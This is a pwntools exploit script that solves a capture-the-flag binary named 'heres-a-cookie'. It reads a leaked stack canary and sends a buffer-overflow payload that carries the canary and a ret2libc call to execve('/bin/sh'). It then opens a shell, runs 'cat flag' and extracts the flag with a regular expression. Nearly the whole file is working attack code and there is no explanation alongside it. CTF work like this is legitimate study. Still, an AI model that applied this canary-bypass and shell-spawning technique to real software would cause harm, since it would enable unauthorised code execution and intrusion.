from pwn import *
import re

elf = ELF('./heres-a-cookie')
libc = ELF('/lib/i386-linux-gnu/libc.so.6')
io = elf.process()

# from vmmap
libc_base = 0xf7dd2000

# calculated function addresses
execve = libc_base + libc.symbols['execve']
bin_sh = libc_base + next(libc.search(b"/bin/sh"))

# leak cookie from output
io.recvuntil(b"cookie:")
leak = io.recvline().strip()
cookie = int(leak, 16)


payload = b"A" * 128 # padding
payload += p32(cookie) # stack canary
payload += b"B" * 12 # realign stack

# execve("/bin/sh", 0, 0)
payload += p32(execve)
payload += p32(0x0)
payload += p32(bin_sh)
payload += p32(0) + p32(0)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
